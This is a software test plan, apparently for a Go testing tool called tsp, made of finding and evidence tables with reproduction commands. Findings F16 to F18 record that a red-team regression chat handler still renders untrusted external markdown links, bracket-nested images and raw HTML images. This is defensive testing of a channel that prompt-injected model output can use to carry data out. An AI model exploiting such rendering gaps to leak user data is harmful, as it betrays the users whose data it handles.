History from before the admitted-evidence rule is kept verbatim in
`docs/testing/test-plan-archive.md`; this plan starts after it.

# Test plan — <app / module>

Created: <date> · Last updated: <date> · Plan path: `docs/testing/test-plan.md` · Sandbox: <worktree / container / scratchpad> · Findings precision: <confirmed+fixed> / <rows with a verdict>
Baseline: `<git rev>` · untracked files: <count> · fingerprint: `<assets/fingerprint.sh output>` (a change is anything that differs from this fingerprint, not raw `git status`; the plan itself is excluded)

Tables are the format: prose never replaces a row.
A finding is a row whose cell opens with `path:line` and one line of finding. The path is a file with an
extension (`src/a.js:5`), a dotfile (`.gitignore:1`) or a conventional build file (`Makefile:3`); a
directory or a `host:port` is not a location.
A finding that lives only in prose does not exist for the scorer.

## Inventory

| Surface | Entry points | Owner module | Notes |
|---|---|---|---|

## Ranked targets

Rows are never removed by budget; budget changes order and status only. Rows contributed by a
sibling in the layer sweep name that sibling in "Sibling skill".

| Target | Blast radius | Churn / past fixes | Consequence class | Existing evidence | Altitude | Target rung | Sibling skill | Verdict | Status | Run |
|---|---|---|---|---|---|---|---|---|---|---|

Verdicts: probe · pin · none. Statuses: pending · in progress · done · blocked · n/a.
A `none` verdict is created with status `n/a`; the execution ratio excludes `n/a` rows.

## Real-run recipes

How each critical journey is driven for real (`real-run-validation`), so EXECUTE never rediscovers it.

| Journey | Start command | Data setup | Sample requests | Expected observable |
|---|---|---|---|---|

## Layer matrix

The `Run` column identifies which bounded run owns each layer and target row; leave it blank for unscoped work.

| Layer | Skill | Scope | Status | Run |
|---|---|---|---|---|
| Security | `appsec-adversarial-auditor` | auth boundaries, untrusted input, secrets; deterministic output controls of the garak-hit regression template | done |  |
| Runtime and faults | `runtime-reliability-testing`, `resilience-fault-injection` | n/a: pure string-rendering template; no load, latency or fault-injection surface | n/a |  |
| Persistence and migrations | `database-persistence-testing` | n/a: no persistence, database or migration surface | n/a |  |
| Architecture conformance | `clean-architecture-audit` | n/a: single-file demo handler and test; no layer boundary to enforce | n/a |  |
| Critical e2e journeys | `real-run-validation` | n/a: template functions are the application surface; no deployed journey exists | n/a |  |
| Sandbox | `docker-test-containers` | n/a: no external service or ephemeral container dependency | n/a |  |

Statuses: pending · in progress · done · blocked · n/a. `plan gaps` counts a row as swept when its
status cell reads `done`, `fixed` or `closed`, and drops `n/a`, `na`, `none` and `skipped` from the
denominator entirely; the `Skill` cell only labels the rows still owed. In a plan that declares
`Light:`, every `n/a` row also states its reason in the `Scope` cell, and the declared blast radius
(`Light: <blast radius> · touches <classes>`) must be corroborated by the plan: either it equals a
`Target` cell in Ranked targets exactly (a directory works this way), or it is a file path the plan
cites somewhere as `path:line`. Write the path without `:line` in the declaration; the check compares
it with the part of each citation before the colon.

## Not testing, on purpose

| Target | Reason |
|---|---|

## Characterization (legacy)

| Test | Behavior pinned | Believed correct? | Promote or delete after the change |
|---|---|---|---|

## Execution log

| Date | Target | Rung reached | Findings (path:line) | Promoted tests | Evidence (ledger id) | Notes |
|---|---|---|---|---|---|---|

## Findings

A rejected or wontfix finding is a known non-issue: it is never re-proposed unless the fingerprint
of its cited files changed; when a run skips it, it cites the row. Severity is the consequence
class: money moved or lost, data destroyed or corrupted, a permission or tenant boundary, a
silently wrong answer a human will act on, a visible error, cosmetic; always state whether data is
safe. A `confirmed` or `fixed` finding names the promoted test that asserts the promised behaviour,
so it is red on the current code and green once fixed (rule 13); a test written the other way round
is a characterization test and says so in its name. A finding that never got a test stays `open`,
reason `not pinned`.
The fingerprint cell holds the `assets/fingerprint.sh` output, one or more git SHAs, `-` when none
is recorded, or `pending` while the value is owed; `plan check` refuses anything else.

| Id | Finding (path:line, one line) | Severity (consequence class) | Data safe? | Evidence id | Pinning test (suite path :: test name) | Status | Verdict by / date | Reason | Cited-files fingerprint at verdict | Causality (`introduced` / `pre-existing` / `unknown`) | Reproduction |
|---|---|---|---|---|---|---|---|---|---|---|---|
| F1 | internal/bench/reading.go:129 | silently wrong answer a human will act on: the comparison's estimate and interval | yes - no stored data is read or written; the verdict line is the only surface | E1 | internal/bench/reading_test.go :: TestCaughtDifferenceKeepsEveryRunOfACase | fixed | tsp 0.9.2 - 2026-11-28 | A reading with --runs above 1 stores one Result per run; pairing cases by last result made the caught estimate depend on which run was scored last (0/2 instead of 2/4 in the witness). clusterCases now sums every run of a case. Introduced and fixed inside this unreviewed change, so no committed code exhibits it: the reproduction would have been the witness before the fix. | - | introduced |  |
| F2 | internal/bench/reading.go:96 | silently wrong answer a human will act on: a one-case comparison reported outside noise | yes - no stored data is read or written; the verdict line is the only surface | E2 | internal/bench/reading_test.go :: TestCaughtDifferenceNeedsTwoCases | fixed | tsp 0.9.2 - 2026-11-28 | With one case every bootstrap resample is that same case, so the interval collapsed onto the point estimate and the tool claimed outside noise from one cluster. CaughtDifference answers unavailable below two cases. Introduced and fixed inside this unreviewed change, so no committed code exhibits it. | - | introduced |  |
| F3 | bench/cases/x08-session-replay/KEY.json:1 three new router cases reused the x01, x02 and x03 prefixes of existing cases, so every reference by prefix was ambiguous | misleading measurement | yes | E3 | internal/bench/corpus_ids_test.go TestCorpusCasePrefixesAreUnique | fixed | self-run (tsp on tsp), 2026-12-02 | renumbered to x08, x09, x10; the new rule failed on the three collisions and passes after | - | introduced | go test ./internal/bench -run ^TestCorpusCasePrefixesAreUnique$ -count=1 |
| F4 | internal/bench/router.go:32 no bench case declares router.open_question, so S7 (an undefined promise is asked, never guessed) is never measured | misleading measurement | yes | E4 | internal/bench/router_open_question_test.go TestRouterCorpusMeasuresAnOpenQuestion | fixed | self-run (tsp on tsp), 2026-12-02 | added x11-seat-holds, whose README leaves releasing a free seat unstated; E7 and E8 green, E4 was red | - | introduced | go test ./internal/bench -run ^TestRouterCorpusMeasuresAnOpenQuestion$ -count=1 |
| F5 | internal/bench/router_test.go:283 integration-rehearsal is exempt from the needed-case rule because bench workspaces are single-commit repositories, so its selection rate is unmeasurable and no reading says so | misleading measurement | yes | E5 | internal/bench/router_test.go TestRouterSummaryNamesTheTechniquesItCannotMeasure | fixed | self-run (tsp on tsp), 2026-12-02 | the summary now lists techniques no case needs under 'selection unmeasured'; E6 green, red before | - | introduced | go test ./internal/bench -run ^TestRouterCorpusCoversEveryTechnique$ -count=1 |
| F6 | internal/buildinfo/buildinfo.go:11 a version bump to 0.9.6 committed on this feature branch made it conflict with the pending #551 branch in SKILL.md, buildinfo.go and feedback_test.go | blocked delivery | yes | E9 | tsp rehearse --base origin/main --with feat/551-integration-rehearsal (exit 0, both combinations clean) | fixed | self-run (tsp on tsp), 2026-12-02 | found by tsp rehearse (#551) run on this branch; the bump commit was dropped and the version is decided at release | - | introduced | git merge-tree --write-tree --name-only feat/551-integration-rehearsal HEAD |
| F7 | assets/skills/test-strategy/assets/model-driver.mjs:99 the shrinker simplified one argument at a time and only toward strings of the failing run, so a quantity shared by two steps never shrank and the pinned example kept add("c", 15) | misleading measurement | yes | E10 | internal/assets/model_driver_test.go TestModelDriverShrinksArgumentsToTheSmallestThatStillFail | fixed | self-run (tsp on tsp), 2026-12-03 | found by a mutation probe that survived; values now shrink together first and strings toward the smallest any generated sequence drew | - | introduced | go test ./internal/assets -run ^TestModelDriverShrinksArgumentsToTheSmallestThatStillFail$ -count=1 |
| F8 | internal/replay/replay.go:164 the replay tests never reached a change that differs only in exit status or only in standard error, so dropping either from the comparison stayed green | misleading measurement | yes | E11 | cmd/tsp/replay_test.go TestReplayComparesTheExitStatusAndStandardError | fixed | self-run (tsp on tsp), 2026-12-03 | found by two surviving mutants; pinned by a test with one change per stream, plus a test refusing an intended name the recording does not hold | - | introduced | go test ./cmd/tsp -run ^TestReplayComparesTheExitStatusAndStandardError$ -count=1 |
| F9 | internal/matrix/matrix.go:190 a failed environment's detail was the tail of the output, so on a real Node 18 run the TypeError naming Object.groupBy was pushed out by stack frames and only the TAP summary showed | misleading measurement | yes | E12 | cmd/tsp/matrix_test.go TestMatrixNamesTheEnvironmentWhereTheSuiteFails | fixed | self-run (tsp on tsp), 2026-12-03 | found by running tsp matrix on x15 against docker node:18-alpine; the detail now leads with the first error line | - | introduced | go test ./cmd/tsp -run ^TestMatrixNamesTheEnvironmentWhereTheSuiteFails$ -count=1 |
| F10 | internal/impact/impact.go:268 running tsp impact on its own uncommitted diff listed dozens of unrelated bench functions as callers of run, missed every new file and attributed an edited dispatch table to the function above it | misleading measurement | yes | E13 | cmd/tsp/impact_test.go TestImpactKeepsCallersToTheSymbolsOwnPackage | fixed | self-run (tsp on tsp), 2026-12-03 | found by the self-run; now untracked files are read and searched, a line after a function closes belongs to none, callers stay in the symbol's module or project, other Go packages must qualify the name, and comment or string mentions are not calls | - | introduced | go test ./cmd/tsp -run ^TestImpact -count=1 |
| F11 | cmd/tsp/replay.go:102 tsp replay joined a command-line --recording or --intended path with --cwd, so a path written from the invoking directory was doubled and the replay reported unavailable | usability | yes | E14 | cmd/tsp/replay_test.go TestReplayFindsFilesNamedFromTheInvokingDirectory | fixed | self-run (tsp on tsp), 2026-12-04 | found while replaying the x18 bank import from the repository root; a relative path now resolves against --cwd first, then the invoking directory, so the established form keeps working | - | pre-existing | go test ./cmd/tsp -run ^TestReplay -count=1 |
| F12 | cmd/tsp/impact.go:53 tsp impact took the .codegraph directory as a built index, so on a clone of a repository that tracks .codegraph/.gitignore it asked CodeGraph, which failed, and reported CodeGraph failed instead of no index | misleading measurement | yes | E15 | cmd/tsp/impact_test.go TestImpactWithoutABuiltIndexUsesTextSearch | fixed | self-run (tsp on a real project, fintec a49ea63), 2026-12-04 | found running tsp impact on fintec a49ea63 in a fresh clone; the index is now .codegraph/codegraph.db | - | pre-existing | go test ./cmd/tsp -run ^TestImpact -count=1 |
| F13 | internal/bench/redcheck.go:545 redcheck read only the first word of the package.json test script, so cross-env ... jest fell back to node --test and a red Jest test was reported as no new test | misleading measurement | yes | E16 | internal/bench/redcheck_test.go TestInferPackageTestRunner | fixed | tsp on a real project, fintec a49ea63, 2026-12-04 | found on fintec, whose test script is cross-env ... jest; after the fix redcheck runs npx jest and names the agent's red test in 4 s | - | pre-existing | go test ./internal/bench -run ^TestInferPackageTestRunner$ -count=1 |
| F14 | internal/plan/plan.go:76 plan init on a repository whose declaration names the last topic's plan only offered --force, which would replace that plan, so the agent wrote no plan at all; a --spec given text failed with a bare open error | workflow blocker | yes | E17 | cmd/tsp/plan_init_guidance_test.go TestPlanInitOnAnotherTopicsPlanNamesANewPath | fixed | tsp on a real project, fintec a49ea63, 2026-12-04 | found when a TSP agent on fintec a49ea63 stopped after two refused plan init calls; with the guidance the next runs planned under their own path, used tsp impact and found (+12) read as -12 and mixed date separators | - | pre-existing | go test ./cmd/tsp -run ^TestPlanInit -count=1 |
| F15 | internal/findings/locate.go:71 | false debt: a fixed witness is reported as unresolved | yes: reads files, writes no data | E18 | internal/findings/linked_worktree_test.go TestS1BAWitnessNamedAfterItsPathKeepsTheNarrowerBody | fixed | implementation writer, 2026-12-04 | the file-name reading runs only when no named body matched, so the narrower body stays what a review compares | - | introduced | a node test titled tests/same.test.js whose failure lives outside its body: record, keep the witness byte for byte, change an unrelated line, then check |
| F16 | assets/skills/llm-redteam/assets/garak-hit-regression/chat_handler.py:36 | a permission or tenant boundary: untrusted external markdown-link URL reaches rendered output | yes - no stored data is read or written; the rendered output is the only surface | E19 | assets/skills/llm-redteam/assets/garak-hit-regression/test_garak_hit_regression.py :: test_fixed_handler_blocks_external_markdown_link | confirmed | self-run (TSP on skill asset), 2026-12-21 | Rule 11 promises external URL/image not rendered and the catalog's web_injection control says Block/proxy untrusted external image/link URLs in markdown renderer; handle_chat_fixed only replaces _MD_IMAGE_RE (images), so a markdown link keeps https:// in output | - | introduced | uv run --with pytest python -m pytest assets/skills/llm-redteam/assets/garak-hit-regression/test_garak_hit_regression.py::test_fixed_handler_blocks_external_markdown_link -q |
| F17 | assets/skills/llm-redteam/assets/garak-hit-regression/chat_handler.py:16 | a permission or tenant boundary: a valid markdown image with nested alt brackets keeps its external URL | yes - no stored data is read or written; the rendered output is the only surface | E20 | assets/skills/llm-redteam/assets/garak-hit-regression/test_garak_hit_regression.py :: test_fixed_handler_blocks_image_with_nested_brackets_in_alt_text | confirmed | self-run (TSP on skill asset), 2026-12-21 | Rule 11 promises external URL/image not rendered; _MD_IMAGE_RE uses [^\]]* for alt text, so the valid CommonMark image ![a [b]](url) is not matched and handle_chat_fixed leaves the external URL in output | - | introduced | uv run --with pytest python -m pytest assets/skills/llm-redteam/assets/garak-hit-regression/test_garak_hit_regression.py::test_fixed_handler_blocks_image_with_nested_brackets_in_alt_text -q |
| F18 | assets/skills/llm-redteam/assets/garak-hit-regression/chat_handler.py:21 | a permission or tenant boundary: a raw HTML <img> with an external URL is returned active | yes - no stored data is read or written; the rendered output is the only surface | E21 | assets/skills/llm-redteam/assets/garak-hit-regression/test_garak_hit_regression.py :: test_fixed_handler_neutralizes_raw_html_image | confirmed | self-run (TSP on skill asset), 2026-12-21 | Rule 11 promises external URL/image not rendered; _render_markdown only escapes the alt/src of matched markdown images and passes raw HTML through, so handle_chat_fixed returns an active <img> tag with the external URL | - | introduced | uv run --with pytest python -m pytest assets/skills/llm-redteam/assets/garak-hit-regression/test_garak_hit_regression.py::test_fixed_handler_neutralizes_raw_html_image -q |
| F19 | internal/bench/skill_reads.go:280 | silently wrong answer a human will act on: reports empty skill_reads (none opened) when a retry's transcript could not be parsed | yes - reads transcripts and writes only benchmark result JSON | E22 | internal/bench/skill_reads_test.go :: TestSkillReadsUnparseableRetryReportsNotRecorded | fixed | self-run (tsp on tsp), 2026-12-22 | mergeSkillReads returned []string{} when dst was empty and src was nil, so a retry whose transcript failed to parse reported none opened instead of not recorded; fixed to return nil when dst is empty and src is nil | - | introduced | go test ./internal/bench -run ^TestSkillReadsUnparseableRetryReportsNotRecorded$ -count=1 |
| F20 | internal/bench/skill_reads.go:55 | silently wrong answer a human will act on: reports empty skill_reads (none opened) when Pi skill roots are unknown | yes - reads config files only | E23 | internal/bench/skill_reads_test.go :: TestSkillReadsPiUnknownConfigReportsNotRecorded | fixed | self-run (tsp on tsp), 2026-12-22 | piSkillDirs swallowed settings.json read/JSON errors and runnerSkillScope marked configured=true even with neither settings.json nor skills dir; piSkillDirs now returns ok=false when config roots are unknown so skill_reads is nil | - | introduced | go test ./internal/bench -run ^TestSkillReadsPiUnknownConfigReportsNotRecorded$ -count=1 |
| F21 | internal/bench/skill_reads.go:16 | silently wrong answer a human will act on: drops Antigravity read_file skill reads and reports none opened | yes - reads transcripts only | E24 | internal/bench/skill_reads_test.go :: TestSkillReadsAgyReadFileCapitalPathArg | fixed | self-run (tsp on tsp), 2026-12-22 | readToolNames accepted read_file but readArgKeys omitted capital Path used by Antigravity read_file calls; added Path to readArgKeys | - | introduced | go test ./internal/bench -run ^TestSkillReadsAgyReadFileCapitalPathArg$ -count=1 |
| F22 | internal/bench/skill_reads.go:170 | silently wrong answer a human will act on: drops partially quoted shell paths and reports none opened | yes - parses command strings in memory | E25 | internal/bench/skill_reads_test.go :: TestSkillReadsShellPartiallyQuotedPath | fixed | self-run (tsp on tsp), 2026-12-22 | addCommand flushed the current token on every closing quote, splitting paths like "/tmp/cfg/skills"/test-strategy/SKILL.md in half; closing a quote now leaves flushing to word separators or EOF | - | introduced | go test ./internal/bench -run ^TestSkillReadsShellPartiallyQuotedPath$ -count=1 |
| F23 | internal/bench/skill_reads.go:244 | misleading measurement: counts an existing skill subdirectory as an opened skill file | yes - reads filesystem metadata only | E26 | internal/bench/skill_reads_test.go :: TestSkillReadsIgnoresSubdirectoryPath | fixed | self-run (tsp on tsp), 2026-12-22 | extractSkillPath only rejected trailing slashes and top-level skill directories, so ls on skills/<skill>/references was recorded as an opened file; existing directories are now skipped | - | introduced | go test ./internal/bench -run ^TestSkillReadsIgnoresSubdirectoryPath$ -count=1 |
| F24 | internal/bench/codex_agent.go:143 | silently wrong answer a human will act on: bare generic error JSON marks stream as recorded with zero reads | yes - parses stream in memory | E27 | internal/bench/skill_reads_test.go :: TestSkillReadsCodexBareErrorEventIsNotRecorded | fixed | self-run (tsp on tsp), 2026-12-22 | parseCodexStream called reads.markRecognized() on bare type:error events, so a generic or foreign error line produced skill_reads: [] instead of nil; removed markRecognized from case error | - | introduced | go test ./internal/bench -run ^TestSkillReadsCodexBareErrorEventIsNotRecorded$ -count=1 |
| F25 | internal/findings/loop.go:650 | silently wrong answer (dropped defect witness) | yes | E28 | internal/findings/loop_second_pass_test.go :: TestSecondPassRefreshesPendingBaseAfterRevertedFix | fixed | self-run (tsp on tsp), 2026-12-22 | Entering second-pass kept a stale loop.Pending from a reverted focused round instead of snap, so record judged round-2 witnesses against the reverted-away fixed code and exited 1 dropping TestSecond; fixed by setting l.Pending = snap when !l.SecondPass \|\| l.Pending == "" | - | introduced | go test ./internal/findings -run ^TestSecondPassRefreshesPendingBaseAfterRevertedFix$ -count=1 |
| F26 | internal/findings/loop.go:693 | misleading loop step (skips broken suite) | yes | E29 | internal/findings/loop_second_pass_test.go :: TestSecondPassSettlesBrokenSuiteBeforeAsking | fixed | self-run (tsp on tsp), 2026-12-22 | wantSecondPass returned true whenever an open finding existed even when another recorded suite failed to run test by test (Status suite), contradicting the rule that a suite item is fixed first; fixed by returning false when any item has status suite | - | introduced | go test ./internal/findings -run ^TestSecondPassSettlesBrokenSuiteBeforeAsking$ -count=1 |
| F27 | internal/findings/loop.go:696 | misleading loop step (unsettled rejected witness) | yes | E30 | internal/findings/loop_second_pass_test.go :: TestSecondPassSettlesRejectedRemovalIfRejectedAfterAsked | fixed | self-run (tsp on tsp), 2026-12-22 | After second-pass was asked, rejecting the only open finding returned tsp round 2 claiming no test failed on the unmodified code instead of settling removal of the rejected test; fixed by settling rejected items when no open witness remains and keeping l.Pending until source changes or the feature is disabled | - | introduced | go test ./internal/findings -run ^TestSecondPassSettlesRejectedRemovalIfRejectedAfterAsked$ -count=1 |
| F28 | internal/findings/loop.go:656 | cosmetic (contradictory message text) | yes | E31 | internal/findings/loop_second_pass_test.go :: TestSecondPassDoesNotClaimNoFailingTestWhenWontfixRemainsFailing | fixed | self-run (tsp on tsp), 2026-12-22 | With only wontfix findings failing (zero open witnesses), decide emitted bench.RoundFollowup(nil) claiming no test failed on the unmodified code directly above the wontfix note saying it kept failing; fixed via secondPassPrompt in loop.go without altering bench.RoundFollowup | - | introduced | go test ./internal/findings -run ^TestSecondPassDoesNotClaimNoFailingTestWhenWontfixRemainsFailing$ -count=1 |
| F29 | assets/hosts/pi/tsp.ts:3131 | minor robustness: unhandled exception in settleRun instead of stopping the loop with commit-request-unanswered | yes - reads git status only, writes no repository data | E32 | assets/hosts/pi/tsp.test.mjs :: headless: throwing probe.state on second dirty refusal still stops with fallback message | fixed | self-run (tsp on tsp), 2026-12-22 | new line called probe.state(loopCwd) directly instead of the existing readState(loopCwd) helper (tsp.ts:2626); changed to readState(loopCwd) so a throwing probe falls back to the dirty-tree refusal message and stops the loop cleanly | - | introduced | node --test --test-name-pattern='throwing probe.state' assets/hosts/pi/tsp.test.mjs |
| F30 | internal/findings/coverage.go:358 | silently wrong answer a human will act on: false covered (exit 0) for unattacked production commits added after Pending | yes - reads git trees and writes only coverage metadata in the branch registry | E34 | internal/findings/coverage_test.go :: TestCoveragePendingRoundDoesNotCoverCommitAfterPending | fixed | self-run (tsp on tsp), 2026-12-22 | recordCoverage used start (current HEAD) instead of Round.End (the pinned Pending commit) when extending coverage for a later round opened by Pending, so both normal Pending round 2 and second-pass round 2 marked unattacked production files committed after Pending as covered (exit 0) while findings.Next immediately reported tsp round 3; fixed to extend up to Round.End and fail closed (Scoped=true) if extendCoverage fails | - | introduced | go test ./internal/findings -run '^TestCoveragePendingRoundDoesNotCoverCommitAfterPending$' -count=1 |
| F31 | internal/findings/coverage.go:538 | silently wrong answer a human will act on: uncommitted working-tree edits flip waiver true/false for committed HEAD | yes - read-only coverage check; does not modify files or registry | E35 | internal/findings/coverage_test.go :: TestCoverageWaiverMatchesCommittedHeadNotWorkingTree | fixed | self-run (tsp on tsp), 2026-12-22 | Coverage called check.Waived(top, curFiles, check.Deps{}) which hashed working-tree bytes instead of HEAD's committed blobs, so a dirty edit hid a valid HEAD waiver and a dirty revert matching a stale waiver faked waiver=true for an unwaived HEAD; fixed via headWaiverReader reading production files from curDiff HEAD OIDs while still reading .tsp-waiver.json from the working tree | - | introduced | go test ./internal/findings -run '^TestCoverageWaiverMatchesCommittedHeadNotWorkingTree$' -count=1 |

Statuses: open · confirmed · fixed · gap-closed · rejected · wontfix.
`gap-closed` is a behaviour that was correct but untested, now held by the promoted test it names; like
`confirmed` and `fixed` it owes that test. A repaired finding is settled with
`tsp plan settle --id <id> --status fixed` when its witness passes, and `fixed` is never typed by hand.

## Security candidates

This optional table records security dispositions separately from Findings statuses; older plans do not
need it. Name the actor, their effective authority, resource, action and boundary. For `confirmed`,
record the observed boundary violation and cite an executed, observed Evidence ledger row. For `blocked`,
record the missing fact and a safe validation step; do not assign a confirmed severity. For `rejected`,
cite the executed, observed ledger row that refutes the claim. Use `-` for inapplicable fields. A plan
check validates the recorded structure and references, not whether an observation is truthful or proves
an actual violation. Use one Security candidates section with one table and a distinct ID for each populated
row. Promote actionable findings to Findings using its existing statuses and evidence.

| Id | Actor | Authority | Resource | Action | Boundary | Evidence id | Disposition | Observed boundary violation | Missing fact | Safe validation step | Refuting evidence id |
|---|---|---|---|---|---|---|---|---|---|---|---|

## Candidate reviews

Optional, and separate from `Security candidates`: a candidate row's `Disposition` is its author's claim,
while a review is a second answer to it. One row per review of an existing candidate, naming its
`Candidate id`. `Reviewer` names who did the review, and `Independence attestation` is the literal
`attested`, recording that the reviewer states they did not produce the candidate. `Refutation attempt`
records a real attempt to refute the claimed path, and `Effective controls` records the controls found to
prevent it. `Outcome` is `confirmed`, `rejected` or `blocked`. A `confirmed` or `rejected` review cites an
executed, observed Evidence ledger row that is decisive; a `blocked` review names the specific `Blocker`
that still has to be resolved. Use `-` for inapplicable cells. A candidate keeps its own disposition
whether or not it is reviewed, and a review confirmation never replaces the author's disposition.

`plan check` validates the recorded structure and references, not whether the reviewer was truly
independent or whether the cited evidence proves the claim: an attestation and a table cannot mechanically
prove identity or truth. Test verification is a different instrument: `tsp verify` freezes the candidate
in a read-only worktree and asks a second session for a verdict document, publishing `.tsp-verify.json`,
while a review row is a plan record a human reads. Use one section with one table and a distinct review
id; duplicate sections or ids, malformed tables, dangling candidate or evidence references, and an
outcome without its required evidence are refused.

| Id | Candidate id | Reviewer | Independence attestation | Refutation attempt | Effective controls | Outcome | Decisive evidence id | Blocker |
|---|---|---|---|---|---|---|---|---|

## Security coverage

Optional, and separate from both Findings and Security candidates: one row per surface, boundary,
subsystem or attack class the security audit considered. `Source` is the `path:line` that locates the
work, so a coverage claim can be checked against the code it names; `Kind` is `surface`, `boundary`,
`subsystem` or `attack class`. A `covered` row cites an executed, observed Evidence ledger row, and
coverage without observed evidence is refused rather than counted. `blocked` and `deferred` state why
the work is not covered and stay owed in `plan gaps`; `excluded` states why the item is not
applicable, so a reasoned exclusion leaves the denominator the way an `n/a` layer does. Use `-` for
inapplicable cells. Plans without this section remain valid.

| Id | Source | Kind | Subject | Disposition | Reason | Evidence id |
|---|---|---|---|---|---|---|

## Evidence ledger

One row per conclusion you executed and observed (`observado`). `razonado` items go under
"Hypotheses" below, never here.

`Admit` holds ONE bare shell command, with no backticks and no placeholders, because `Executed` is
prose a human reads and `Admit` is the command the binary runs. `Digest` holds the `sha256:` digest of the
canonical output, written by `tsp plan admit --execute --record <id>` rather than by hand.

A pin only means something over output that holds still, so `--execute` runs each admitted command twice:
the second run is the probe, and a row whose two observations disagree is refused as unstable instead of
pinned. A zero exit whose output shows a skipped Go test or a filter that matched nothing is refused as
`tests-not-run`, so a Go test row runs `go test -v`, where a skip is visible. `Normalize` is the escape hatch for the part of an output that legitimately moves, such as an
elapsed time: it holds a Go regular expression whose every match becomes `X` before hashing. Leave it empty
the first time and fill it only when the probe names what moves, keeping it as narrow as that part — a
pattern broad enough to swallow the output turns the pin into decoration. `plan admit` refuses a row whose
`Admit` is absent, whose `Digest` is unpinned, or whose output does not hold still.

`plan check` reads the row a settled finding cites: a `confirmed`, `fixed` or `gap-closed` row must name an
Evidence id whose row carries a non-empty `Admit`, a `sha256:` `Digest` and a readable `Mode` (an empty cell is
`host`, as the ledger defines it), because a verdict is worth no more than the observation behind it, while an
`open` finding — an unverified claim — owes none of them. It reads their shape, not their origin: a digest typed
by hand has the shape of one that ran, so only re-running the command proves it did. A plan written before this rule is migrated one cited row at a time with
`tsp plan admit --execute --record <id>`, which writes `Digest` and `Mode` together; a claim whose command
cannot run is demoted to a Hypothesis (or to Status `open`) rather than left claiming verification.

`Mode` says where the observation was taken, and a pin is only comparable inside the mode it was taken in,
because the same command digests differently in a container than on this machine. An empty cell means `host`,
which is where every pin taken before the column existed was taken. `--sandbox` runs each command in a
container with the tree mounted read-only and no network, and a row that tries to write is refused instead
of admitted. `--record` writes both cells, so recording is how a row's mode gets set; a row pinned in one mode
and checked in the other is refused as a mode mismatch, rather than as a digest mismatch that would say
nothing about why the digests disagree. Only a pin has a mode: a row that carries no digest is refused for the
missing pin, not told it was pinned somewhere.

`Mutate` is the machine half of a falsifiability claim: `<old> => <new> @ <path>:<line>`, one textual edit whose
old text must occur exactly once in that file and on that line, naming a file inside the tree. It is a value and
not a command because a replay has to be able to undo exactly what it did, and an edit admits an exact inverse
while a command does not. A row that declares one is claiming its own command goes red under the edit and green
without it, so the claim is checked rather than believed: `plan admit` refuses a mutation it cannot parse, find,
or tell apart from another, and under `--sandbox` it replays the claim — the edit lands on a copy of the tree git
knows, the command must fail there, the file is put back and its bytes verified, and the command must pass again.
A row whose command survives the edit, or whose restored half fails, is refused; outside `--sandbox` there is no
copy to edit and put back, so the claim is refused rather than admitted unchecked. `Mutation or negative control →
result` stays prose for a human to read; `Mutate` is the part a binary can act on and undo.

A `Mutate` cell may also hold a survey: several edits separated by ` ;; ` (space, two semicolons, space), each
checked before any runs and each replayed on its own copy. An edit prefixed `~ ` is declared equivalent, so the
command must stay green under it instead of going red; one that goes red is refused as `mutation-not-equivalent`.
The first edit that breaks its declaration refuses the row and is named by its position (`edit 2 of 3`), and an
admitted survey reports its tally (`2 killed, 1 equivalent`). An edit whose own text contains ` ;; ` cannot be
written in a cell.

`Mutate` sees production code only. A test that asserts against a double reimplementing the rule under test
survives every edit, because the edit lands in code the test never runs, so the matrix reports it green and the
test proves the double. Read what a test is asserting before trusting its row: a reversion that cannot reach the
assertion is not evidence that the assertion holds.

`Expect` says which way the command must exit: empty or `pass` for zero, `fail` for a FAIL_TO_PASS test
observed red. With `fail` only an exit from 1 to 125 qualifies (126, 127 and signals mean the command never
ran as a test, a timeout or a sandbox refusal keeps its own reason, and a zero exit is refused as
`expected-failure-passed`), and the output is pinned exactly as a passing
command's is, so it should show the failing test's name: a compile error must not be able to stand in for the red
test. Prefer it over `! cmd`, which also passes on a compile failure. `Expect` beside `Mutate` is refused, because
a mutation already defines its own red and green runs.

Every row carries exactly one cell per header column (14 here); an empty cell stays as `| |`. An observation that is a `None`, a refusal, or a "cannot be measured" is a pass
nowhere: before it counts, `Observed` names the real input that reaches that branch, one real file per common
source rather than a stub built for the probe. A rejection no real input produces is a gap in the claim, not
evidence for it, so it goes under Hypotheses until an input is named. A literal
`|` inside a cell is written `\|`, or it splits the cell and `plan check` refuses the row. `tsp plan add-evidence`
writes a ledger row from flags, escaping `|` and leaving `Digest` and `Mode` empty. Add the ledger
row before `tsp plan add-finding` names it: that command writes the Findings row only and refuses
an Evidence id the ledger does not carry.

| Id | Claim | Executed | Admit | Inputs and parameters | Observed | Digest | Normalize | Mode | Mutate | Expect | Mutation or negative control → result | Reproduction | Label (`observado` / `razonado`, literal) |
|---|---|---|---|---|---|---|---|---|---|---|---|---|---|
| E1 | the caught estimate and its interval cover every run of a case, not only the last one | go test ./internal/bench -run TestCaughtDifferenceKeepsEveryRunOfACase -count=1 | go test ./internal/bench -run TestCaughtDifferenceKeepsEveryRunOfACase -count=1 | case a runs 2/2 and 0/2 against 2/2 and 2/2; control case b caught twice | the witness failed on the pre-fix code with 'caught difference 0/2 vs 2/2', the last run standing for the case; with every run summed it prints 4/6 vs 6/6 | sha256:bcec5899dac60fb65ec0f5bfc9e935070854584d5bb09467c91620b980eb7143 | \([0-9.]+s\) | host |  | pass |  |  | observado |
| E2 | a case-clustered interval needs at least two cases; one cluster cannot separate an arm difference from that case's own noise | go test ./internal/bench -run TestCaughtDifferenceNeedsTwoCases -count=1 | go test ./internal/bench -run TestCaughtDifferenceNeedsTwoCases -count=1 | one case a: 0/2 before, 2/2 after | the one-case comparison printed 'caught difference 0/2 vs 2/2 is outside noise (95% case-clustered bootstrap interval: +1.000 to +1.000 over 1 case)'; with the two-case floor it answers unavailable | sha256:bcec5899dac60fb65ec0f5bfc9e935070854584d5bb09467c91620b980eb7143 | \([0-9.]+s\) | host |  | pass |  |  | observado |
| E3 | no two bench cases share a <letters><number> prefix; before the rename x01, x02 and x03 were each claimed twice | go test of the corpus prefix rule after renumbering the three router cases | go test ./internal/bench -run ^TestCorpusCasePrefixesAreUnique$ -count=1 | bench/cases as committed on feat/552-technique-router plus the renamed x08/x09/x10 | ok github.com/alesierraalta/tsp/internal/bench | sha256:26004e0984dae97cde754f5301152847116c0177a8f3cbc7f03ff0034e2d97d7 | [0-9.]+s | host |  |  | red before the rename: x01-archive-intake and x01-session-replay share the prefix x01 (same for x02, x03) |  | observado |
